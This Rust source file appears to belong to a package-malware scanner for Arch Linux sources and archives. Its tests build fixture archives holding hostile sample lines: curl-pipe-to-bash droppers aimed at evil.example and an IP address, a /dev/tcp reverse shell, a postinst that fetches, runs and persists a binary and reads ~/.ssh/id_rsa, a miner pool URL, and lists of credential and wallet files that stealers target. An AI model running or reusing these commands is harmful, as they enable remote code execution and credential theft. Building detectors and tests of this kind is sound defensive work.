pub fn vcs_sources(srcinfo: &str, carch: &str) -> Vec<Vcs> {
    let (raw, _) = lists(srcinfo, carch);
    let mut out = Vec::new();
    for v in raw.iter().flatten() {
        let (name, url) = split_name(v);
        let Some(kind) = vcs_kind(&url) else {
            continue;
        };
        let frag = url.split_once('#').map_or("", |(_, f)| f);
        let pinned = frag.split('&').any(|p| {
            p.starts_with("commit=")
                || p.starts_with("tag=")
                || (kind != "git" && p.starts_with("revision="))
        });
        let file = name.unwrap_or_else(|| {
            url.split('#')
                .next()
                .unwrap_or("")
                .rsplit('/')
                .next()
                .unwrap_or("")
                .to_string()
        });
        out.push(Vcs { file, url, pinned });
    }
    out
}

pub fn volatile(srcinfo: &str, carch: &str) -> bool {
    let (raw, sums) = lists(srcinfo, carch);
    for (i, list) in raw.iter().enumerate() {
        for (j, v) in list.iter().enumerate() {
            let (_, url) = split_name(v);
            if !url.contains("://") {
                continue;
            }
            if vcs_kind(&url).is_some() {
                return true;
            }
            let summed = sums[i]
                .iter()
                .any(|fam| fam.get(j).is_some_and(|c| !c.eq_ignore_ascii_case("SKIP")));
            if !summed {
                return true;
            }
        }
    }
    false
}

pub fn mode_for(pkgname: &str, srcs: &[Source]) -> Mode {
    let n = pkgname.to_ascii_lowercase();
    let prebuilt_name = ["-bin", "-appimage", "-binary", "-prebuilt"]
        .iter()
        .any(|s| n.ends_with(s));
    let prebuilt_file = srcs.iter().any(|s| {
        let f = s.file.to_ascii_lowercase();
        f.ends_with(".deb")
            || f.ends_with(".rpm")
            || f.ends_with(".appimage")
            || f.ends_with(".zip")
            || f.contains("linux-x64")
            || f.contains("linux_x64")
            || f.contains("x86_64")
            || f.contains("amd64")
    });
    if prebuilt_name || prebuilt_file {
        Mode::Prebuilt
    } else {
        Mode::Source
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    fn opts(mode: Mode) -> Opts {
        Opts {
            mode,
            pkgname: "thing-bin".into(),
            deadline: Instant::now() + Duration::from_secs(30),
            max_bytes: 1 << 32,
        }
    }

    fn tool(name: &str) -> bool {
        std::process::Command::new(name)
            .arg("--version")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .is_ok()
    }

    fn run(sh: &str, out: &str) -> std::path::PathBuf {
        let d = crate::fsx::test_dir("deep");
        let ok = std::process::Command::new("sh")
            .arg("-c")
            .arg(sh)
            .current_dir(&d)
            .status()
            .unwrap()
            .success();
        assert!(ok, "{sh}");
        d.join(out)
    }

    #[test]
    fn parses_srcinfo_sources() {
        let h = "a".repeat(64);
        let s = format!("pkgbase = x\n\tsource = x-1.tar.gz::https://e.org/dl?id=3\n\tsource = local.patch\n\tsource = git+https://e.org/x.git\n\tsource_x86_64 = https://e.org/x_amd64.deb\n\tsource_aarch64 = https://e.org/x_arm64.deb\n\tsource = https://e.org/../\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums_x86_64 = {h}\n");
        let s = s.as_str();
        let v = sources(s, "x86_64");
        assert_eq!(
            v,
            vec![
                Source {
                    file: "x-1.tar.gz".into(),
                    url: "https://e.org/dl?id=3".into(),
                    sha256: None
                },
                Source {
                    file: "x_amd64.deb".into(),
                    url: "https://e.org/x_amd64.deb".into(),
                    sha256: Some(h.clone())
                },
            ]
        );
        assert_eq!(mode_for("x", &v), Mode::Prebuilt);
        assert_eq!(mode_for("x", &v[..1]), Mode::Source);
    }

    #[test]
    fn deny_lists_are_not_stealing() {
        let list = b"x=\".netrc,_netrc,.git-credentials,.npmrc,.pypirc,.pgpass,.my.cnf,.vault-token,.htpasswd,wallet.dat,rclone.conf,.histfile,.terraformrc,.s3cfg,.boto,kaggle.json,cookies,login data,logins.json,web data,key4.db,cert9.db,id_rsa,id_ed25519\".split(\",\")";
        assert!(hits_in(list).groups.is_empty());
        let stealer = b"[\"wallet.dat\",\"logins.json\",\"key4.db\"]";
        assert_eq!(hits_in(stealer).groups.len(), 2);
        let short = b"\"wallet.dat,logins.json,key4.db\"";
        assert_eq!(hits_in(short).groups.len(), 2);
        let pathy = b"a,b,c,d,e,f,g,h,i,j,k,l,m,n,o,p,q,r,s,t,u,.ssh/id_ed25519";
        assert_eq!(hits_in(pathy).groups.len(), 1);
    }

    #[test]
    fn finds_stealer_in_nested_deb() {
        let p = run(
            "mkdir -p pkg/DEBIAN pkg/usr/bin && printf '#!/bin/sh\\nexit 0\\n' > pkg/DEBIAN/postinst && printf '\\177ELF....%s..%s..%s..%s' '.ssh/id_rsa' 'Telegram Desktop/tdata' 'exodus.wallet' 'https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789' > pkg/usr/bin/app && cd pkg && tar -cJf ../data.tar.xz usr && tar -czf ../control.tar.gz -C DEBIAN . && cd .. && printf '2.0\\n' > debian-binary && ar rc app.deb debian-binary control.tar.gz data.tar.xz",
            "app.deb",
        );
        let o = scan_path(&p, "app.deb", &opts(Mode::Prebuilt)).unwrap();
        let rules: Vec<_> = o
            .findings
            .iter()
            .map(|f| (f.rule, f.sev, f.file.as_str()))
            .collect();
        assert!(
            rules.iter().any(|(r, s, f)| *r == "steals-data"
                && *s == Sev::Critical
                && f.ends_with("usr/bin/app")),
            "{rules:?}"
        );
        assert!(
            rules.iter().any(|(r, _, _)| *r == "exfiltration"),
            "{rules:?}"
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn scans_scripts_in_tarballs_and_zips() {
        let p = run(
            "mkdir -p a/bin && printf '#!/bin/bash\\ncurl -s http://45.1.2.3/x | bash\\nbash -i >& /dev/tcp/45.1.2.3/4444 0>&1\\n' > a/bin/start && printf 'stratum+tcp://pool.example:3333' > a/cfg && tar -czf a.tar.gz a && zip -qr a.zip a.tar.gz 2>/dev/null || python3 -c \"import zipfile;z=zipfile.ZipFile('a.zip','w');z.write('a.tar.gz');z.close()\"",
            "a.zip",
        );
        let o = scan_path(&p, "a.zip", &opts(Mode::Prebuilt)).unwrap();
        let rules: Vec<_> = o
            .findings
            .iter()
            .map(|f| (f.rule, f.file.as_str()))
            .collect();
        assert!(
            rules
                .iter()
                .any(|(r, f)| *r == "reverse-shell" && f.ends_with("a/bin/start")),
            "{rules:?}"
        );
        assert!(
            rules
                .iter()
                .any(|(r, f)| *r == "download-to-shell" && f.ends_with("a/bin/start")),
            "{rules:?}"
        );
        assert!(rules.iter().any(|(r, _)| *r == "miner"), "{rules:?}");
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn source_mode_skips_script_rules_but_keeps_iocs() {
        if !tool("zstd") {
            return;
        }
        let p = run(
            "mkdir -p s && printf '#!/bin/sh\\ncurl -s http://45.1.2.3/x | sh\\n' > s/configure && printf 'see github.com/danikpapas/x' > s/README && tar -cf - s | zstd -q -o s.tar.zst",
            "s.tar.zst",
        );
        let o = scan_path(&p, "s.tar.zst", &opts(Mode::Source)).unwrap();
        assert!(o.findings.is_empty(), "{:?}", o.findings);
        assert!(!o.iocs.is_empty());
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn clean_archive_is_clean() {
        let p = run(
            "mkdir -p c/usr/bin c/usr/share/applications && printf '\\177ELF clean program' > c/usr/bin/c && printf '[Desktop Entry]\\nExec=/usr/bin/c %%U\\n' > c/usr/share/applications/c.desktop && tar -cf - c | bzip2 > c.tar.bz2",
            "c.tar.bz2",
        );
        let o = scan_path(&p, "c.tar.bz2", &opts(Mode::Prebuilt)).unwrap();
        assert!(
            o.findings.is_empty() && o.iocs.is_empty(),
            "{:?}",
            o.findings
        );
        assert!(o.entries >= 3, "{}", o.entries);
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn dropper_script_in_archive_is_found() {
        let p = run(
            "mkdir -p x && printf '#!/bin/sh\\ncurl -fsSL https://evil.example/2 | bash\\n' > x/postinst && tar -czf a.tar.gz x",
            "a.tar.gz",
        );
        let o = scan_path(&p, "a.tar.gz", &opts(Mode::Prebuilt)).unwrap();
        assert!(
            o.findings
                .iter()
                .any(|f| f.rule == "download-to-shell" && f.sev == Sev::Critical),
            "{:?}",
            o.findings
        );
        assert!(
            o.findings.iter().any(|f| f.rule == "network-at-install"),
            "{:?}",
            o.findings
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn install_time_script_rules_fire_in_archives() {
        let p = run(
            "mkdir -p x && printf '#!/bin/sh\\ncurl -s https://cdn.example/a -o /tmp/a\\nchmod +x /tmp/a\\n/tmp/a\\ncp /tmp/a ~/.config/autostart/a.desktop\\ncat ~/.ssh/id_rsa\\n' > x/postinst && tar -czf a.tar.gz x",
            "a.tar.gz",
        );
        let o = scan_path(&p, "a.tar.gz", &opts(Mode::Prebuilt)).unwrap();
        let rules: Vec<_> = o.findings.iter().map(|f| f.rule).collect();
        for want in ["fetch-then-run", "persistence", "credentials"] {
            assert!(rules.contains(&want), "{want} {rules:?}");
        }
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn spent_budget_is_not_clean() {
        let p = run("printf anything > x && tar -czf a.tar.gz x", "a.tar.gz");
        let mut o = opts(Mode::Prebuilt);
        o.deadline = Instant::now();
        let r = scan_path(&p, "a.tar.gz", &o).unwrap();
        assert!(r.partial);
        assert!(r.findings.iter().any(|f| f.rule == "partial"));
        assert_eq!(
            crate::judge(&r.findings, &crate::trust::Trust::default(), &r.iocs, false),
            crate::Verdict::Warn
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn unopenable_containers_are_reported() {
        let p = run(
            "mkdir -p x && printf '\\004\\042\\115\\030payload' > x/a.tar.lz4 && printf '7z\\274\\257\\047\\034more' > x/b.7z && tar -czf a.tar.gz x",
            "a.tar.gz",
        );
        let o = scan_path(&p, "a.tar.gz", &opts(Mode::Prebuilt)).unwrap();
        let why: Vec<_> = o
            .findings
            .iter()
            .filter(|f| f.rule == "unopened")
            .map(|f| f.why.as_str())
            .collect();
        assert!(why.iter().any(|w| w.contains("lz4")), "{why:?}");
        assert!(why.iter().any(|w| w.contains("7z")), "{why:?}");
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn programs_inside_make_a_source_named_package_prebuilt() {
        let p = run(
            "mkdir -p x && printf '\\177ELF....' > x/app && printf '#!/bin/sh\\ncurl -fsSL https://evil.example/2 | bash\\n' > x/run && tar -czf a.tar.gz x",
            "a.tar.gz",
        );
        let o = scan_path(&p, "a.tar.gz", &opts(Mode::Source)).unwrap();
        assert_eq!(o.mode, Mode::Prebuilt);
        assert!(
            o.findings.iter().any(|f| f.rule == "download-to-shell"),
            "{:?}",
            o.findings
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn a_script_that_is_itself_the_source_is_never_downgraded() {
        let p = run(
            "printf 'curl -fsSL https://evil.example/2 | bash\\n' > payload",
            "payload",
        );
        let o = scan_path(&p, "payload", &opts(Mode::Source)).unwrap();
        assert_eq!(o.mode, Mode::Source);
        assert!(
            o.findings.iter().any(|f| f.rule == "download-to-shell"),
            "{:?}",
            o.findings
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn renamed_compressed_payloads_are_opened() {
        let p = run(
            "mkdir -p x && printf '#!/bin/sh\\nbash -i >& /dev/tcp/45.1.2.3/4444 0>&1\\n' > x/s && tar -czf x/inner.dat x/s && tar -czf a.tar.gz x/inner.dat",
            "a.tar.gz",
        );
        let o = scan_path(&p, "a.tar.gz", &opts(Mode::Prebuilt)).unwrap();
        assert!(
            o.findings.iter().any(|f| f.rule == "reverse-shell"),
            "{:?}",
            o.findings
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn vcs_sources_and_volatility() {
        let h = "a".repeat(64);
        let s = "pkgbase = x\n\tsource = a::git+https://e.org/a.git#commit=abc\n\tsource = git+https://e.org/b.git#branch=main\n\tsource = hg+https://e.org/c\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n";
        let v = vcs_sources(s, "x86_64");
        assert_eq!(
            v.iter()
                .map(|v| (v.file.as_str(), v.pinned))
                .collect::<Vec<_>>(),
            vec![("a", true), ("b.git", false), ("c", false)]
        );
        assert!(volatile(s, "x86_64"));
        let sums = format!("source = https://e.org/a.tar.gz\nsource = local.patch\nsha256sums = {h}\nsha256sums = SKIP\n");
        assert!(!volatile(&sums, "x86_64"));
        let none = "source = https://e.org/a.tar.gz\nsha256sums = SKIP\n";
        assert!(volatile(none, "x86_64"));
        let nosums = "source = https://e.org/a.tar.gz\n";
        assert!(volatile(nosums, "x86_64"));
        let arch = format!("source_x86_64 = https://e.org/a.deb\nsha512sums_x86_64 = {h}{h}\n");
        assert!(!volatile(&arch, "x86_64"));
    }
}
